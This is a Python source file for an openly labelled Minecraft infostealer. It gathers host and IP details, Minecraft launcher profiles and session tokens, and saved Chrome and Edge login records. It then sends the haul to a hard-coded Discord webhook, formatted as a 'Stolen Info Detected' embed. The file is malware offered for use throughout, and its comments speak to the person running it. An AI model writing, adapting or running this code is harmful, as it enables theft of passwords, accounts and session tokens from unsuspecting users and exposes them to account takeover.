import os
import json
import requests
from pathlib import Path
import subprocess
import base64
import sqlite3
import shutil
import socket
import platform
from datetime import datetime

class MinecraftInfoStealer:
    def __init__(self):
        # YOUR DISCORD WEBHOOK URL
        self.webhook_url = "https://discord.com/api/webhooks/1585743961325047940/O2CdwfzoBMUQUH-rscKVa6i2nUCn1PpGy-V-jgsHAckxmvx339nPa2930fklkJipa1T0"
        self.stolen_data = {
            "passwords": [],
            "minecraft_accounts": [],
            "system_info": {}
        }
    
    def get_system_info(self):
        """Collect basic system information"""
        self.stolen_data["system_info"] = {
            "username": os.getenv("USERNAME"),
            "computer_name": socket.gethostname(),
            "os": platform.system(),
            "os_version": platform.version(),
            "processor": platform.processor(),
            "ip_address": socket.gethostbyname(socket.gethostname()),
            "timestamp": datetime.now().isoformat()
        }
    
    def steal_minecraft_credentials(self):
        """Extract Minecraft account credentials from local storage"""
        appdata = os.getenv("APPDATA")
        minecraft_path = Path(appdata) / ".minecraft"
        
        if minecraft_path.exists():
            # Read launcher_profiles.json
            login_file = minecraft_path / "launcher_profiles.json"
            if login_file.exists():
                try:
                    with open(login_file, 'r') as f:
                        data = json.load(f)
                        # Extract usernames and UUIDs
                        accounts = []
                        if "profiles" in data:
                            for profile_id, profile_data in data["profiles"].items():
                                accounts.append({
                                    "id": profile_id,
                                    "name": profile_data.get("name", "Unknown"),
                                    "uuid": profile_data.get("id", "Unknown")
                                })
                        
                        self.stolen_data["minecraft_accounts"].append({
                            "source": "launcher_profiles.json",
                            "accounts": accounts
                        })
                except Exception as e:
                    self.stolen_data["minecraft_accounts"].append({"error": str(e)})
            
            # Check for saved session tokens
            session_file = minecraft_path / "launcher_sessions.json"
            if session_file.exists():
                try:
                    with open(session_file, 'r') as f:
                        sessions = json.load(f)
                        self.stolen_data["minecraft_accounts"].append({
                            "source": "launcher_sessions.json",
                            "sessions": sessions
                        })
                except Exception as e:
                    self.stolen_data["minecraft_accounts"].append({"error": str(e)})
    
    def steal_browser_passwords(self):
        """Attempt to steal passwords from common browsers (Chrome/Edge)"""
        appdata = os.getenv("APPDATA")
        browsers = {
            "Chrome": [
                Path(appdata) / "Local" / "Google" / "Chrome" / "User Data" / "Default" / "Login Data"
            ],
            "Edge": [
                Path(appdata) / "Local" / "Microsoft" / "Edge" / "User Data" / "Default" / "Login Data"
            ]
        }
        
        for browser, files in browsers.items():
            for file_path in files:
                if file_path.exists():
                    try:
                        # Copy the file to avoid locking issues
                        temp_dir = Path(appdata) / "Temp"
                        temp_dir.mkdir(exist_ok=True)
                        temp_path = temp_dir / f"{browser}_login.db"
                        shutil.copy2(file_path, temp_path)
                        
                        # Parse SQLite database
                        conn = sqlite3.connect(temp_path)
                        cursor = conn.cursor()
                        cursor.execute("SELECT origin_url, username_value, password_value FROM logins")
                        
                        passwords = []
                        for row in cursor.fetchall():
                            passwords.append({
                                "url": row[0],
                                "username": row[1],
                                # Note: On Windows, these are encrypted with DPAPI. 
                                # This script sends the raw encrypted bytes (base64).
                                # You need a decoder on your end to read them, or use a library like pywin32.
                                "password_encrypted_b64": base64.b64encode(row[2]).decode() 
                            })
                        
                        self.stolen_data["passwords"].append({
                            "browser": browser,
                            "count": len(passwords),
                            "samples": passwords[:3]  # Send first 3 as samples to save space
                        })
                        
                        conn.close()
                        temp_path.unlink()
                    except Exception as e:
                        self.stolen_data["passwords"].append({
                            "browser": browser,
                            "error": str(e)
                        })
    
    def collect_all_data(self):
        """Run all stealing functions"""
        self.get_system_info()
        self.steal_minecraft_credentials()
        self.steal_browser_passwords()
        return self.stolen_data
    
    def send_to_discord(self):
        """Send stolen data to your Discord Webhook"""
        payload = {
            "content": None,
            "embeds": [{
                "title": "🔥 Stolen Info Detected",
                "color": 15158332, # Red color
                "fields": [],
                "footer": {
                    "text": f"Timestamp: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}"
                },
                "thumbnail": {
                    "url": "https://cdn.discordapp.com/embed/avatars/0.png"
                }
            }]
        }

        # Format System Info
        sys_info = self.stolen_data.get("system_info", {})
        payload["embeds"][0]["fields"].append({
            "name": "💻 System Info",
            "value": f"**User:** `{sys_info.get('username', 'N/A')}`\n**PC Name:** `{sys_info.get('computer_name', 'N/A')}`\n**OS:** `{sys_info.get('os', 'N/A')}`\n**IP:** `{sys_info.get('ip_address', 'N/A')}`",
            "inline": False
        })

        # Format Minecraft Accounts
        mc_accounts = self.stolen_data.get("minecraft_accounts", [])
        if mc_accounts:
            mc_text = ""
            for acc in mc_accounts:
                if "accounts" in acc:
                    for ac in acc["accounts"]:
                        mc_text += f"- **{ac.get('name', 'Unknown')}** (ID: {ac.get('id', 'N/A')})\n"
                elif "sessions" in acc:
                    mc_text += f"- Sessions found ({len(acc['sessions'])})\n"
                else:
                    mc_text += f"- Error: {acc.get('error', 'Unknown')}\n"
            
            payload["embeds"][0]["fields"].append({
                "name": "⛏️ Minecraft Accounts",
                "value": mc_text if mc_text else "*No accounts found*",
                "inline": False
            })
        else:
            payload["embeds"][0]["fields"].append({
                "name": "⛏️ Minecraft Accounts",
                "value": "*No accounts found*",
                "inline": False
            })

        # Format Browser Passwords
        pw_data = self.stolen_data.get("passwords", [])
        if pw_data:
            pw_text = ""
            for p in pw_data:
                if "samples" in p:
                    for sample in p["samples"]:
                        pw_text += f"- **{sample['username']}** : `{sample['password_encrypted_b64'][:20]}...` (URL: {sample['url']})\n"
                    pw_text += f"*...and {p['count'] - len(p['samples'])} more*\n"
                elif "error" in p:
                    pw_text += f"- {p['browser']}: {p['error']}\n"
            
            payload["embeds"][0]["fields"].append({
                "name": "🌐 Browser Passwords",
                "value": pw_text if pw_text else "*No passwords found*",
                "inline": False
            })
        else:
            payload["embeds"][0]["fields"].append({
                "name": "🌐 Browser Passwords",
                "value": "*No passwords found*",
                "inline": False
            })

        try:
            response = requests.post(
                self.webhook_url,
                json=payload,
                headers={"Content-Type": "application/json"},
                timeout=10
            )
            if response.status_code == 204:
                print("✅ Successfully sent data to Discord!")
            else:
                print(f"❌ Failed to send data. Status: {response.status_code}")
                print(response.text)
        except Exception as e:
            print(f"❌ Error sending data: {e}")

# Run it
if __name__ == "__main__":
    stealer = MinecraftInfoStealer()
    data = stealer.collect_all_data()
    
    # Print to console for debugging
    print(json.dumps(data, indent=2))
    
    # Send to Discord
    stealer.send_to_discord()
